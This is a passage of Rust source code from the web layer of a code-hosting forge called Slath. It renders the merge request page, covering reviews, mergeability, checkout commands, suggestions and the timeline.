        "up_to_date" if v.update => link("Update branch", "refresh-cw", "#update-branch"),
        _ => None,
    };
    // The first unmet requirement's words would repeat its row just
    // below, so the card's reason stays empty: the headline and strip
    // say how far it is, the rows say what's missing.
    Card {
        headline,
        reason: String::new(),
        tone,
        action,
        rows: mb.requirements,
        since,
        mergeable: false,
        up_to_date,
        unviewed,
        all_unviewed: false,
        unviewed_href,
        owner_areas,
        skipped,
        waiting: Vec::new(),
        passed_later: Vec::new(),
        tier_ladder,
    }
}

async fn heading(
    state: &AppState,
    subject: &Subject,
    a: &RepoAccess,
    m: MergeRequest,
) -> Result<MrHeading, AppError> {
    let (icon, st, text) = state_view(&m);
    let source_exists = match m.source_repo_id {
        Some(src) => slath_git::refs::read(
            &state.runner,
            &state.services.repo_path(src),
            &slath_git::args::RefName::parse(m.source_ref.clone())
                .map_err(|_| AppError::not_found())?,
        )
        .await
        .map_err(|e| AppError::internal(&e))?
        .is_some(),
        None => false,
    };
    let perms = state.services.mr_perms(subject, a, &m);
    let me = match subject {
        Subject::User { id, .. } => Some(*id),
        _ => None,
    };
    let reviewed = me.is_some()
        && state
            .services
            .mr_reviews(&m)
            .await?
            .iter()
            .any(|r| r.counts && r.review.reviewer_id == me);
    let mb = state.services.mr_mergeability(a, &m).await?;
    // Under the one-maintainer policy, the maintainer reviews their own.
    let alone = m.state == "open"
        && me.is_some()
        && m.author_id == me
        && mb
            .one_maintainer
            .as_ref()
            .is_some_and(|o| o.applies && o.maintainer.as_ref().map(|(u, _)| *u) == me);
    // Only the accountable person may review a bot's work; the rest is
    // checked for them alone.
    let bot_review = !alone
        && match me {
            Some(u) if mb.accountable.id() == Some(u) => {
                state.services.offers_accountable_review(&m, u).await?
            }
            _ => false,
        };
    let acts = state
        .services
        .accountable_actions(subject, a, &m, &mb.accountable)
        .await?;
    let can_hand_over = acts.hand_over && mb.accountable.offered_to.is_none();
    let viewer = Viewer {
        author: me.is_some() && m.author_id == me,
        edit: perms.edit,
        merge: a.can(subject, Action::MrMerge),
        review: (me.is_some() && a.can(subject, Action::MrReview) && m.author_id != me)
            || alone
            || bot_review,
        push: a.can(subject, Action::RepoPush),
        update: state.services.may_update_branch(subject, a, &m).await,
        reviewed,
        enable_policy: (mb.approvals_stuck.is_some_and(|x| x.policy_helps)
            && a.can(subject, Action::ProtectionManage))
        .then(|| {
            format!(
                "/{}/{}/settings/protections#single_maintainer",
                a.repo.namespace, a.repo.name
            )
        }),
        take: acts.take,
        triage: perms.triage,
    };
    let since = state
        .services
        .since_last_review(subject, a, &m)
        .await?
        .map(|(_, n)| n)
        .filter(|n| *n > 0);
    let base = mr_url(&a.repo.namespace, &a.repo.name, m.number, "");
    let facts = mb.facts.as_ref().map(super::facts::panel);
    let changed = state.services.mr_changed_paths(&m).await?;
    let agent_config = AgentConfig::new(&changed, mb.facts.as_ref());
    let waiting = wait_chips(
        &mb.waiting_on,
        &a.repo.review_reminder_days,
        time::OffsetDateTime::now_utc(),
    );
    let mut card = card(&m, mb, &viewer, since, &base);
    card.waiting = waiting;
    let services = &state.services;
    let (mut has_queue, mut queue) = (false, None);
    if m.state == "open" {
        let of = services.merge_queue_of(m.repo_id, &m.target_branch);
        has_queue = of.await?.is_some();
        queue = super::merge_queue::place(state, subject, a, &m).await?;
    }
    card.queued(has_queue, queue.as_ref());
    // A linked merge request merges with its group, in the group's box.
    if let Some(act) = card.action.as_mut()
        && act.href.as_deref() == Some(&format!("{base}#merge-form"))
        && state.services.mr_is_linked(&m).await?
    {
        act.href = Some(format!("{base}#group-merge"));
    }
    let may_allow = a.can(subject, Action::RepoPush)
        && (a.can(subject, Action::RepoSettings)
            || !state.services.allowances_need_admin(a.repo.id).await?);
    let held = slath_service::push_protection::HeldSource::of(&m).map(|h| HeldView {
        head: short(&h.head).to_owned(),
        may_allow,
        incomplete: h.incomplete,
        findings: h
            .findings
            .into_iter()
            .map(|f| HeldFindingView {
                place: match (&f.path, f.place.as_str()) {
                    (Some(p), _) => format!("{p} line {} in commit {}", f.line, short(&f.object)),
                    (None, "tag_message") => format!("message of tag {}", short(&f.object)),
                    _ => format!("message of commit {}", short(&f.object)),
                },
                allow: may_allow.then(|| {
                    format!(
                        "/{}/{}/-/secret-scan/allow?fingerprint={}&rule={}",
                        a.repo.namespace,
                        a.repo.name,
                        f.fingerprint,
                        enc(&f.rule)
                    )
                }),
                description: f.description,
                rule: f.rule,
                excerpt: f.excerpt,
            })
            .collect(),
    });
    let source_repo = match m.source_repo_id {
        Some(id) if id != m.repo_id => state.services.mr_source_name(&m).await?,
        _ => None,
    };
    let waits = match state.services.source_waits(&m).await? {
        Some(why) => Some(WaitsView {
            access_ended: why == slath_service::source_consent::SourceWaits::AccessEnded,
            may_agree: state.services.may_publish_source(subject, &m).await?,
        }),
        None => None,
    };
    let can_set_edits =
        m.state == "open" && state.services.may_set_maintainer_edits(subject, &m).await;
    let n = m.number;
    let branch = m.source_branch();
    // A fork merge request is the branch mr/<n> here for those involved,
    // fetched over the address that authenticates.
    let fork_branch = source_repo.is_some() && me.is_some();
    let sees = fork_branch && state.services.sees_mr_branch(subject, &m).await;
    let checkout_form =
        (fork_branch && !sees).then(|| mr_url(&a.repo.namespace, &a.repo.name, n, "/checkout"));
    let auth_url = state
        .config
        .server
        .public_url
        .join(&format!("/-/auth/{}/{}.git", a.repo.namespace, a.repo.name));
    let mr_branch = format!("mr/{n}");
    let git_checkout = if sees {
        format!(
            "git fetch {u} {b}:{b} && \\\ngit switch {b}",
            u = shell_quote(&auth_url),
            b = shell_quote(&mr_branch)
        )
    } else {
        format!(
            "git fetch origin refs/merge-requests/{n}/head && \\\ngit switch --detach FETCH_HEAD"
        )
    };
    // jj fetches branches only: a fork's branch comes from the fork unless
    // mr/<n> shows here.
    let jj_checkout = match &source_repo {
        Some(_) if sees => format!(
            "jj git remote set-url origin {u} && \\\njj git fetch --branch {b} && \\\njj bookmark track {t} && \\\njj new {b}",
            u = shell_quote(&auth_url),
            b = shell_quote(&mr_branch),
            t = shell_quote(&format!("{mr_branch}@origin"))
        ),
        Some(r) => {
            let remote = r.split('/').next().unwrap_or("fork").to_owned();
            format!(
                "jj git remote add {rm} {url} && \\\njj git fetch --remote {rm} --branch {b} && \\\njj new {at}",
                rm = shell_quote(&remote),
                url = shell_quote(&state.config.server.public_url.join(&format!("/{r}.git"))),
                b = shell_quote(&branch),
                at = shell_quote(&format!("{branch}@{remote}"))
            )
        }
        None => format!(
            "jj git fetch --remote origin --branch {b} && \\\njj new {r}",
            b = shell_quote(&branch),
            r = shell_quote(&format!("{branch}@origin"))
        ),
    };
    // The tabs count what the current revision has.
    let (commits, files) = match state.services.mr_revisions(&m).await?.last() {
        Some(r) => (r.commit_count.to_string(), changed.len().to_string()),
        None => (String::new(), String::new()),
    };
    let watching = if matches!(subject, Subject::Anonymous) {
        None
    } else {
        Some(state.services.mr_notified(subject, a, &m).await)
    };
    Ok(MrHeading {
        watching,
        alone,
        bot_review,
        facts,
        commits,
        files,
        checkout_form,
        tool: super::repos::tool_choice(state, subject).await?,
        agent_config,
        git_checkout,
        jj_checkout,
        source_repo,
        can_set_edits,
        can_hand_over,
        held,
        waits,
        has_queue,
        queue,
        card,
        perms,
        source_change: source_change(&a.repo, &m),
        source: m.source_branch(),
        created: m.created_at.into(),
        icon,
        state: st,
        state_text: text,
        source_exists,
        can_push: a.can(subject, Action::RepoPush),
        mr: m,
    })
}

#[derive(Template)]
#[template(path = "repo/merge_request.html")]
struct MrPage {
    /// The merge request's own brief.
    brief: super::change_briefs::BriefParts,
    /// What it changes in CI, if it does.
    ci_changes: Option<super::ci_changes::CiChanges>,
    to_review: Vec<super::landings::ToReview>,
    /// Its work order, or the link to delegate a follow-up.
    work_order: Option<super::work_orders::Side>,
    /// The approved plan of the work order this merge request belongs to.
    plan: Option<super::work_orders::PlanPanel>,
    /// Who answers for it, when that's worth a line of its own.
    accountable: Option<AccountableSide>,
    ctx: PageCtx,
    header: RepoHeader,
    h: MrHeading,
    body_html: MarkupHtml,
    body_empty: bool,
    timeline: Vec<TimelineView>,
    message: Option<&'static str>,
    errors: Vec<FieldError>,
    assignees: Vec<String>,
    reviewers: Vec<(String, String)>,
    labels: Vec<slath_db::labels::Label>,
    milestone: Option<String>,
    /// Where the "New since your review" divider goes in the timeline.
    since_at: Option<usize>,
    /// `all`, `unresolved`, or `mine` (Weave: SegmentedFilter).
    show: &'static str,
    unresolved: usize,
    /// The viewer's comments waiting for their review.
    pending: usize,
    /// The viewer may review, and approve (not the author).
    can_review: bool,
    can_approve: bool,
    /// The review form's verdict, "who decides", and comment: as sent
    /// after a failed submit, else empty with Comment chosen.
    review_form: (String, String, String),
    /// The viewer may change who's asked to review.
    can_request: bool,
    /// The viewer last reviewed this earlier revision.
    since_review: Option<i32>,
    /// The latest statuses of the head.
    statuses: Vec<super::StatusRow>,
    /// The viewer may merge: the strategies (default first), the head
    /// they're looking at, and whether the source goes after merging.
    merge_form: Option<MergeForm>,
    update_form: Option<UpdateForm>,
    auto_merge: Option<AutoMergeView>,
    /// The linked group this merge request is in.
    group: Option<super::mr_groups::GroupPanel>,
    /// Agents' context records bound to it.
    context: Vec<super::context_records::RecordRow>,
    /// AI involvement: what Slath saw, and what is claimed.
    involvement: Option<super::involvement::Panel>,
    /// The viewer may link it with others (open, and they may edit it).
    can_link: bool,
    /// They may also change its group: "Link a merge request".
    link_form: bool,
    /// The head, if the viewer can apply a suggestion of the conversation.
    apply_suggestions: Option<String>,
    /// Commands for Git and jj that resolve conflicts with the target.
    conflict_commands: Option<(String, String)>,
}

/// The details column's Accountable section: shown when nobody is
/// accountable, when it isn't the author, or while a handover waits.
struct AccountableSide {
    /// The name, and how they came to be accountable, in words.
    person: Option<(String, String)>,
    offered_to: Option<String>,
    actions: slath_service::accountable::AccountableActions,
}

async fn accountable_side(
    state: &AppState,
    subject: &Subject,
    a: &RepoAccess,
    m: &MergeRequest,
) -> Result<(Option<AccountableSide>, bool), AppError> {
    let acc = state.services.accountable(m).await?;
    let actions = state
        .services
        .accountable_actions(subject, a, m, &acc)
        .await?;
    // Handing over waits for no pending offer.
    let hand_over = actions.hand_over && acc.offered_to.is_none();
    let offered_to = acc.offered_to.map(|(_, n)| n);
    let person = acc.person.map(|p| {
        let how = match (p.how, p.order) {
            ("work_order", Some(n)) => format!("delegated work order {n}"),
            ("bot_owner", _) => "owns the bot".to_owned(),
            ("taken", _) => "took responsibility".to_owned(),
            ("accepted", _) => "accepted a handover".to_owned(),
            _ => "author".to_owned(),
        };
        (p.name, how)
    });
    let own = person.as_ref().is_some_and(|(_, how)| how == "author");
    let side = (!own || offered_to.is_some()).then_some(AccountableSide {
        person,
        offered_to,
        actions,
    });
    Ok((side, hand_over))
}

struct MergeForm {
    strategies: Vec<(String, &'static str)>,
    head: String,
    delete_source: bool,
    /// One of the strategies writes a commit (a merge commit or a squash),
    /// so the form asks for its message.
    writes_message: bool,
}

/// Merge when ready: the form while it isn't set, or what is set.
struct AutoMergeView {
    /// Set: strategy label and who set it.
    set: Option<(&'static str, Who)>,
    /// The viewer may cancel it.
    may_cancel: bool,
    /// Not set: the strategies to choose from (default first).
    strategies: Vec<(String, &'static str)>,
    /// The commit the page shows, the only one that then merges.
    head: String,
}

/// Updating a branch that's behind its target.
struct UpdateForm {
    head: String,
}

fn strategy_label(s: &str) -> &'static str {
    match s {
        "fast-forward" => "Fast-forward",
        "rebase" => "Rebase",
        "merge-commit" => "Merge commit",
        "squash" => "Squash",
        _ => "Other",
    }
}

impl MrPage {
    /// The "New since your review" divider goes before timeline entry `i`.
    fn since_here(&self, i: &usize) -> bool {
        self.since_at == Some(*i)
    }

    fn error(&self, field: &str) -> Option<&str> {
        error_for(&self.errors, field)
    }

    fn label_href(&self, name: &str) -> String {
        format!(
            "/{}/{}/merge-requests?state=open&labels={}",
            self.header.namespace,
            self.header.name,
            enc(name)
        )
    }
}

fn snippet(anchor: &slath_db::mr_threads::Anchor) -> Vec<SnippetLine> {
    let get = |k: &str| -> Vec<String> {
        anchor
            .context
            .get(k)
            .and_then(serde_json::Value::as_array)
            .map(|a| {
                a.iter()
                    .filter_map(|v| v.as_str().map(str::to_owned))
                    .collect()
            })
            .unwrap_or_default()
    };
    let (before, lines, after) = (get("before"), get("lines"), get("after"));
    let start = i64::from(anchor.line_start.unwrap_or(1));
    let first = start - i64::try_from(before.len()).unwrap_or(0);
    before
        .into_iter()
        .map(|t| (t, false))
        .chain(lines.into_iter().map(|t| (t, true)))
        .chain(after.into_iter().map(|t| (t, false)))
        .enumerate()
        .map(|(i, (text, anchored))| SnippetLine {
            no: (first + i64::try_from(i).unwrap_or(0)).to_string(),
            text: slath_markup::reveal_hidden(&text).into_owned(),
            anchored,
        })
        .collect()
}

async fn thread_item(
    state: &AppState,
    subject: &Subject,
    a: &RepoAccess,
    m: &MergeRequest,
    rc: &RefContext,
    t: slath_service::mr_threads::ThreadView,
) -> Result<ThreadItem, AppError> {
    use slath_service::mr_threads::Position;
    let me = match subject {
        Subject::User { id, .. } => Some(*id),
        _ => None,
    };
    let anchor = &t.thread.anchor;
    let brief_location = t.brief.as_ref().map(|b| {
        let item = &b.name;
        let short: Option<String> = b.change.as_ref().map(|c| c.chars().take(8).collect());
        match (short, b.version, b.revision) {
            (Some(short), Some(v), _) => format!("Brief of change {short}, version {v}: {item}"),
            (Some(short), None, _) => format!("Brief of change {short}: {item}"),
            (None, _, Some(r)) => format!("Brief of revision {r}: {item}"),
            (None, _, None) => format!("Brief: {item}"),
        }
    });
    let location = brief_location.or_else(|| {
        anchor.path.as_ref().map(|p| {
            let side = if anchor.side.as_deref() == Some("old") {
                " (removed)"
            } else {
                ""
            };
            match (anchor.line_start, anchor.line_end) {
                (Some(s), Some(e)) if e > s => format!("{p}, lines {s}–{e}{side}"),
                (Some(s), _) => format!("{p}, line {s}{side}"),
                _ => p.clone(),
            }
        })
    });
    let may_apply = m.state == "open" && state.services.may_apply_suggestions(subject, a, m).await;
    let anchored: Vec<String> = anchor
        .context
        .get("lines")
        .and_then(|l| l.as_array())
        .map(|l| {
            l.iter()
                .filter_map(|x| x.as_str().map(str::to_owned))
                .collect()
        })
        .unwrap_or_default();
    let mut comments = Vec::new();
    for (i, c) in t.comments.iter().enumerate() {
        if i == 0 && t.thread.finding.is_some() {
            comments.push(ThreadCommentView {
                id: c.id.to_string(),
                author: Who::account(c.author.clone()),
                resolves: false,
                bot: c.author_bot,
                html: MarkupHtml::from_markup(String::new()),
                html_empty: true,
                pending: false,
                created: c.created_at.into(),
                suggestion: None,
                text: Some(c.body.clone()),
            });
            continue;
        }
        // The suggestion block shows as its own card, so the comment's text
        // goes without it.
        let shown = anchor
            .path
            .as_ref()
            .and_then(|_| slath_markup::suggestion::without_suggestion(&c.body))
            .unwrap_or_else(|| c.body.clone());
        let html = state
            .services
            .render_markdown(subject, Some(rc), &shown)
            .await?;
        let suggestion = anchor
            .path
            .as_ref()
            .and_then(|_| slath_markup::suggestion::suggestion(&c.body))
            .map(|text| {
                let blocked = if anchor.side.as_deref() == Some("old") {
                    Some("It's on removed lines, so it can't be applied.")
                } else if !matches!(t.position, Position::Current { .. }) {
                    Some("Outdated: its lines changed since, so it can't be applied.")
                } else if c.pending {
                    Some("It can be applied once the review is submitted.")
                } else {
                    None
                };
                SuggestionView {
                    old: anchored.clone(),
                    new: text.lines().map(str::to_owned).collect(),
                    can_apply: blocked.is_none() && may_apply,
                    blocked,
                }
            });
        comments.push(ThreadCommentView {
            id: c.id.to_string(),
            html_empty: html.trim().is_empty(),
            suggestion,
            author: Who::account(c.author.clone()),
            resolves: c.resolves,
            bot: c.author_bot,
            html: MarkupHtml::from_markup(html),
            pending: c.pending,
            created: c.created_at.into(),
            text: None,
        });
    }
    let mine =
        me.is_some() && (t.thread.author_id == me || t.comments.iter().any(|c| c.author_id == me));
    let can_resolve = me.is_some()
        && a.can(subject, Action::MrComment)
        && (m.author_id == me || t.thread.author_id == me || a.can(subject, Action::RepoPush));
    Ok(ThreadItem {
        id: t.thread.id.to_string(),
        // A thread on a brief that a newer edit or version replaced.
        outdated: t.position == Position::Outdated || t.brief.as_ref().is_some_and(|b| !b.current),
        stale: t.finding_state == Some("stale"),
        addressed_check: t.addressed_check(),
        from: match &t.position {
            Position::Current { from, .. } => *from,
            _ => None,
        },
        revision: t.thread.revision_seq,
        snippet: if t.brief.is_some() {
            Vec::new()
        } else {
            snippet(anchor)
        },
        brief_quote: t
            .brief
            .as_ref()
            .map(|_| slath_markup::reveal_hidden(&anchored.join("\n")).into_owned()),
        location,
        resolved: t.thread.resolved_at.is_some(),
        resolved_by: t.thread.resolved_by.clone(),
        addressed_by: t
            .thread
            .addressed_at
            .and(t.thread.addressed_by.clone())
            .filter(|_| t.thread.resolved_at.is_none()),
        comments,
        can_resolve,
        lesson_mr: None,
        propose_lesson: None,
        mine,
        finding: t.thread.finding.as_deref().map(finding_label),
    })
}

pub(super) async fn mr_page(
    state: &AppState,
    ctx: PageCtx,
    subject: &Subject,
    mr: (&str, &str, i32),
    message: Option<&'static str>,
    errors: Vec<FieldError>,
) -> Result<Response, AppError> {
    mr_page_showing(
        state,
        ctx,
        subject,
        mr,
        message,
        (errors, None),
        ("all", false, None),
    )
    .await
}

/// The conversation, narrowed by `show` (`all`, `unresolved`, `mine`); with
/// `all_unviewed`, its merge box names every file not viewed by an approver.
async fn mr_page_showing(
    state: &AppState,
    ctx: PageCtx,
    subject: &Subject,
    (ns, repo, number): (&str, &str, i32),
    message: Option<&'static str>,
    // A failed submit's errors, and the review form as it was sent.
    (errors, sent): (Vec<FieldError>, Option<&ReviewForm>),
    (show, all_unviewed, brief_open): (&'static str, bool, Option<usize>),
) -> Result<Response, AppError> {
    let (a, m) = state.services.mr(subject, ns, repo, number).await?;
    let rc = RefContext {
        ns: a.repo.namespace.clone(),
        repo: a.repo.name.clone(),
    };
    let body_html = state
        .services
        .render_markdown(subject, Some(&rc), &m.description)
        .await?;
    let summaries = state.services.revision_summaries(&m).await?;
    // On a bot's merge request, an accountable review is the accountable
    // person's; elsewhere it's the one maintainer's.
    let bot_mr = m.origin == slath_core::origin::Origin::Bot;
    // Only those who may write a brief need to know whether it's a stack.
    let may_brief = slath_service::Services::may_write_brief(subject, &a, &m);
    let changes = if may_brief {
        state.services.mr_stack(&m).await?.entries.len()
    } else {
        0
    };
    let brief = super::change_briefs::mr_parts(
        state,
        &m,
        (ns, repo),
        changes,
        &super::change_briefs::Viewer {
            subject,
            write: may_brief,
            comment: matches!(subject, Subject::User { .. })
                && a.can(subject, slath_core::authz::Action::MrComment),
            open: brief_open,
            remove: super::change_briefs::Removal::of(subject, &a),
        },
    )
    .await?;
    let last_review = state
        .services
        .since_last_review(subject, &a, &m)
        .await?
        .map(|(t, _)| t);
    let mut since_at = None;
    let mut timeline = Vec::new();
    let lessons = state.services.open_lessons(&m).await?;
    let may_propose = state.services.may_propose_lessons(subject, &a);
    for item in state.services.mr_timeline(subject, &a, &m).await? {
        let at = slath_service::mr_reviews::item_time(&item).map(|(t, _)| t);
        if since_at.is_none()
            && let (Some(t), Some(last)) = (at, last_review)
            && t > last
        {
            since_at = Some(timeline.len());
        }
        match item {
            MrTimelineItem::Comment(TimelineItem::Comment {
                comment,
                html,
                hidden,
                own,
            }) => timeline.push(TimelineView::Comment(CommentView {
                bot: comment.author_bot,
                id: comment.id.to_string(),
                author: Who::account(comment.author.clone()),
                created: comment.created_at.into(),
                edited: comment.edited_at.is_some(),
                deleted: comment.deleted_at.is_some(),
                hidden,
                own,
                html_empty: html.is_empty(),
                html: MarkupHtml::from_markup(html),
            })),
            MrTimelineItem::Comment(TimelineItem::Event(..)) => {}
            MrTimelineItem::Thread(t) => {
                let id = t.thread.id;
                let finding = t.thread.finding.is_some();
                let mut item = thread_item(state, subject, &a, &m, &rc, *t).await?;
                // A review lesson: the open merge request made from the
                // thread, else the way to propose one.
                item.lesson_mr = lessons.get(&id).map(|n| (*n, mr_url(ns, repo, *n, "")));
                item.propose_lesson = (may_propose && !finding && item.lesson_mr.is_none())
                    .then(|| mr_url(ns, repo, m.number, &format!("/threads/{id}/lesson")));
                timeline.push(TimelineView::Thread(item));
            }
            MrTimelineItem::Review(v) => {
                let body_html = state
                    .services
                    .render_markdown(subject, Some(&rc), &v.review.body)
                    .await?;
                let (verdict, icon) = match v.review.verdict.as_str() {
                    "approve" if v.review.deferred => ("approved", "users"),
                    "approve" => ("approved", "circle-check"),
                    "request_changes" => ("requested changes", "circle-x"),
                    "accountable_review" if bot_mr => {
                        ("reviewed as the accountable person", "shield")
                    }
                    "accountable_review" => ("reviewed as the only maintainer", "shield"),
                    _ => ("reviewed", "message-square"),
                };
                timeline.push(TimelineView::Review(ReviewItem {
                    id: v.review.id.to_string(),
                    reviewer: Who::account(v.review.reviewer),
                    verdict,
                    icon,
                    revision: v.review.revision_seq,
                    body_empty: body_html.trim().is_empty(),
                    body_html: MarkupHtml::from_markup(body_html),
                    created: v.review.created_at.into(),
                    stale: v.stale,
                    deferred: v.review.deferred.then(|| {
                        v.review
                            .defer_to
                            .clone()
                            .unwrap_or_else(|| "someone else".to_owned())
                    }),
                }));
            }
            MrTimelineItem::Event(e) => {
                let with = e
                    .data
                    .get("merge_request")
                    .and_then(serde_json::Value::as_i64);
                let with = with.and_then(|n| i32::try_from(n).ok());
                let commit = e.data.get("commit").and_then(serde_json::Value::as_str);
                let link = match (with, commit) {
                    (Some(n), _) => Some((mr_url(ns, repo, n, ""), format!("!{n}"))),
                    (None, Some(oid)) => {
                        Some((format!("/{ns}/{repo}/commit/{oid}"), format!("{oid:.10}")))
                    }
                    (None, None) => None,
                };
                let link = link.filter(|_| e.kind == "reverted");
                if let Some(mut v) = event_view(e) {
                    v.link = link;
                    timeline.push(TimelineView::Event(v));
                }
            }
            MrTimelineItem::Referenced(e, src) => timeline.push(TimelineView::Event(EventView {
                icon: "link",
                actor: Who::account(e.actor),
                text: "mentioned this in".to_owned(),
                link: Some((src.path(), src.label())),
                created: e.created_at.into(),
                quiet: false,
            })),
            MrTimelineItem::Revision {
                revision: r,
                previous_head,
            } => timeline.push(TimelineView::Revision(RevisionView {
                seq: r.seq,
                bot: r.pushed_by.as_deref().is_some_and(|p| ctx.is_bot(p)),
                pusher: r.pushed_by.map_or(Who::Unknown, Who::Account),
                commits: r.commit_count,
                since_href: previous_head.is_some().then(|| {
                    mr_url(
                        ns,
                        repo,
                        m.number,
                        &format!("/interdiff?from={}&to={}", r.seq - 1, r.seq),
                    )
                }),
                summary: summaries
                    .get(&r.seq)
                    .and_then(|x| summary_text(x, &m.target_branch)),
                whole_reason: if r.mode == "whole-only" {
                    whole_reason(r.mode_reason.as_deref())
                } else {
                    None
                },
                oid: r.head_oid,
                created: r.created_at.into(),
            })),
        }
    }
    let unresolved = timeline
        .iter()
        .filter(|t| matches!(t, TimelineView::Thread(x) if !x.resolved))
        .count();
    let my_name = ctx.user.as_ref().map(|u| u.name.clone());
    if show != "all" {
        since_at = None;
        timeline.retain(|t| match (show, t) {
            ("unresolved", TimelineView::Thread(x)) => !x.resolved,
            ("mine", TimelineView::Thread(x)) => x.mine,
            ("mine", TimelineView::Comment(c)) => c.author.name() == my_name.as_deref(),
            ("mine", TimelineView::Review(r)) => r.reviewer.name() == my_name.as_deref(),
            _ => false,
        });
    }
    let pending = state.services.pending_comments(subject, &m).await?;
    let timeline = fold_iterations(timeline, &mut since_at, |from, to| {
        mr_url(
            ns,
            repo,
            m.number,
            &format!("/interdiff?from={from}&to={to}"),
        )
    });
    let timeline = fold_events(timeline, &mut since_at);
    let (assignees, requested, labels, milestone) = state.services.mr_details(&m).await?;
    // Each reviewer's state: their current verdict, else the request.
    let mut reviewers: Vec<(String, String)> = requested
        .into_iter()
        .map(|(n, st)| {
            (
                n,
                if st == "requested" {
                    "requested".to_owned()
                } else {
                    String::new()
                },
            )
        })
        .collect();
    for t in &timeline {
        if let TimelineView::Review(r) = t {
            let st = match (r.verdict, r.stale) {
                ("reviewed", _) => None,
                _ if r.deferred.is_some() => Some(format!(
                    "approved, left to {}",
                    r.deferred.as_deref().unwrap_or_default()
                )),
                (_, true) => Some(format!("{}, stale", r.verdict)),
                (v, false) => Some(v.to_owned()),
            };
            let Some(name) = r.reviewer.name() else {
                continue;
            };
            match (reviewers.iter_mut().find(|(n, _)| n == name), st) {
                (Some(e), Some(st)) => e.1 = st,
                (None, Some(st)) => reviewers.push((name.to_owned(), st)),
                (None, None) => reviewers.push((name.to_owned(), "commented".to_owned())),
                (Some(_), None) => {}
            }
        }
    }
    let mut h = heading(state, subject, &a, m.clone()).await?;
    h.card.all_unviewed = all_unviewed;
    let me = match subject {
        Subject::User { id, .. } => Some(*id),
        _ => None,
    };
    let open = m.state == "open";
    let can_review = open && a.can(subject, Action::MrReview) && me.is_some();
    let can_approve = can_review && m.author_id != me;
    let since_review = state.services.last_reviewed_revision(subject, &m).await?;
    let conflicted = h
        .card
        .rows
        .iter()
        .any(|r| r.key == "conflicts" && r.state != "met");
    let conflict_commands = conflicted.then(|| {
        slath_service::merge::conflict_commands(
            &shell_quote(&m.source_branch()),
            &shell_quote(&m.target_branch),
        )
    });
    // A linked merge request merges with its group, in the group's box.
    let group = state
        .services
        .mr_group(subject, (ns, repo, number))
        .await?
        .map(super::mr_groups::GroupPanel::new);
    let context = super::context_records::panel(state, subject, &a, (m.id, m.number), None).await?;
    let involvement = super::involvement::load(state, subject, &a, &m, None).await?;
    let linked = open && group.is_some();
    let queued = h.queue.is_some();
    let can_link = open && me.is_some() && state.services.mr_perms(subject, &a, &m).edit;
    let merge_form =
        if open && !linked && !queued && a.can(subject, Action::MrMerge) && h.card.mergeable {
            let (allowed, default) = state.services.mr_merge_settings(&a).await?;
            let mut strategies: Vec<(String, &'static str)> = allowed
                .iter()
                .map(|x| (x.clone(), strategy_label(x)))
                .collect();
            strategies.sort_by_key(|(x, _)| *x != default);
            Some(MergeForm {
                writes_message: strategies
                    .iter()
                    .any(|(x, _)| matches!(x.as_str(), "merge-commit" | "squash")),
                strategies,
                head: m.head_oid.clone().unwrap_or_default(),
                delete_source: m.delete_source_on_merge,
            })
        } else {
            None
        };
    let apply_suggestions = timeline
        .iter()
        .any(|t| match t {
            TimelineView::Thread(x) => x
                .comments
                .iter()
                .any(|c| c.suggestion.as_ref().is_some_and(|s| s.can_apply)),
            _ => false,
        })
        .then(|| m.head_oid.clone().unwrap_or_default());
    let auto_merge = match state.services.mr_auto_merge(&m).await? {
        _ if linked || queued => None,
        Some(am) if open => Some(AutoMergeView {
            may_cancel: state
                .services
                .may_cancel_auto_merge(subject, &a, &m, &am)
                .await,
            set: Some((strategy_label(&am.strategy), Who::account(am.by))),
            strategies: Vec::new(),
            head: String::new(),
        }),
        None if open && !h.card.mergeable && a.can(subject, Action::MrAutoMerge) => {
            let (allowed, default) = state.services.mr_merge_settings(&a).await?;
            let mut strategies: Vec<(String, &'static str)> = allowed
                .iter()
                .map(|x| (x.clone(), strategy_label(x)))
                .collect();
            strategies.sort_by_key(|(x, _)| *x != default);
            Some(AutoMergeView {
                set: None,
                may_cancel: false,
                strategies,
                head: m.head_oid.clone().unwrap_or_default(),
            })
        }
        _ => None,
    };
    let update_form = (open
        && !h.has_queue
        && !h.card.up_to_date
        && state.services.may_update_branch(subject, &a, &m).await)
        .then(|| UpdateForm {
            head: m.head_oid.clone().unwrap_or_default(),
        });
    let statuses = state.services.mr_statuses(&m).await?;
    let statuses = super::StatusRow::all(&a.repo, statuses);
    let ci_changes = state.services.ci_changes(&m).await?;
    let repo_path = format!("/{}/{}", a.repo.namespace, a.repo.name);
    let ci_changes = super::ci_changes::shown(&repo_path, &ci_changes);
    let to_review = super::landings::ToReview::load(state, subject, (&a, &m)).await?;
    h.card.passed_later = statuses
        .iter()
        .filter(|s| s.passed_later())
        .cloned()
        .collect();
    let plan = super::work_orders::plan_panel(state, &a, &m, &statuses).await?;
    let status = if errors.is_empty() {
        StatusCode::OK
    } else {
        StatusCode::UNPROCESSABLE_ENTITY
    };
    let work_order = super::work_orders::side(
        state,
        subject,
        &a,
        ("merge-requests", m.number, *m.id.as_uuid()),
        m.state == "open",
    )
    .await?;
    let (accountable, _) = accountable_side(state, subject, &a, &m).await?;
    let mut res = render(&MrPage {
        brief,
        to_review,
        ci_changes,
        work_order,
        plan,
        accountable,
        header: RepoHeader::load(state, &a, subject, TAB).await,
        can_request: open && state.services.mr_perms(subject, &a, &m).edit,
        h,
        body_empty: body_html.trim().is_empty(),
        body_html: MarkupHtml::from_markup(body_html),
        timeline,
        since_at,
        show,
        unresolved,
        pending,
        can_review,
        can_approve,
        review_form: sent.map_or_else(
            || ("comment".to_owned(), String::new(), String::new()),
            |f| (f.verdict.clone(), f.defer_to.clone(), f.body.clone()),
        ),
        since_review,
        statuses,
        merge_form,
        update_form,
        auto_merge,
        link_form: can_link && group.as_ref().is_none_or(|g| g.can_edit),
        group,
        context,
        involvement,
        can_link,
        apply_suggestions,
        conflict_commands,
        message,
        errors,
        assignees,
        reviewers,
        labels,
        milestone,
        ctx,
    });
    *res.status_mut() = status;
    Ok(res)
}

#[derive(Deserialize, Default)]
struct StatusQuery {
    status: Option<String>,
    /// `unresolved` or `mine` narrow the conversation.
    show: Option<String>,
    /// `unviewed`: the merge box names every file not viewed by an approver.
    files: Option<String>,
    /// The item of the merge request's brief whose comment form is open.
    brief_comment: Option<usize>,
}

async fn view(
    State(state): State<AppState>,
    ctx: PageCtx,
    session: MaybeSession,
    Path((ns, repo, n)): Path<(String, String, String)>,
    Query(q): Query<StatusQuery>,
) -> Result<Response, AppError> {
    if let (n, Some(format)) = crate::plain::split_suffix(&n) {
        let subject = session.subject();
